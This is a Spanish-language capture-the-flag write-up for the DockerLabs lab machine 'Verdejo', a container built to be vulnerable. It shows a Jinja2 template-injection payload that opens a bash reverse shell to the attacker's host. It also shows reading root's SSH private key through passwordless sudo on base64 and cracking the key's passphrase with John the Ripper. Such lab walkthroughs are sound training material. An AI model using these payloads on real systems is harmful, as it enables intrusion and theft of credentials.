# 🕵️ Writeup — *Verdejo* (DockerLabs)

## 1) Nmap
```bash
nmap -sS -sV -sc -p- 172.17.0.2
```
**Puertos:** `22/tcp (SSH)`, `80/tcp (HTTP)`, `8089/tcp (HTTP)`.

---

## 2) Enumeración
```bash
gobuster dir -u http://172.17.0.2 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,html,txt
```
**Resultado:** sin hallazgos útiles en `80/tcp`.

---

## 3) Acceso inicial (SSTI en 8089)
**Prueba de SSTI**
```
{{7*7}}
```
**Respuesta:** `49` (confirmación).

**Listener en el atacante**
```bash
nc -lvnp 443
```

**Reverse shell (SSTI)**
```
{{ self._TemplateReference__context.joiner.__init__.__globals__.os.popen("bash -c 'bash -i >& /dev/tcp/172.17.0.1/443 0>&1'").read() }}
```

---

## 4) Privilegios
```bash
whoami
id
sudo -l
```
**Permiso relevante:** ejecución de `base64` con `sudo` sin contraseña.

---

## 5) Escalada
**Exfiltrar clave privada de root y crackear passphrase**
```bash
export LFILE=/root/.ssh/id_rsa
sudo base64 $LFILE | base64 -d
```
Guarda el contenido en `id_rsa` local y ajusta permisos:
```bash
chmod 600 id_rsa
```
Convierte a hash y rompe con diccionario:
```bash
ssh2john id_rsa > hash.txt
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
```
Con la passphrase obtenida:
```bash
ssh -i id_rsa root@172.17.0.2
```

---

## 6) Verificación
```bash
whoami
id
```
**Salida esperada:**
```
root
uid=0(root) gid=0(root) groups=0(root)
```
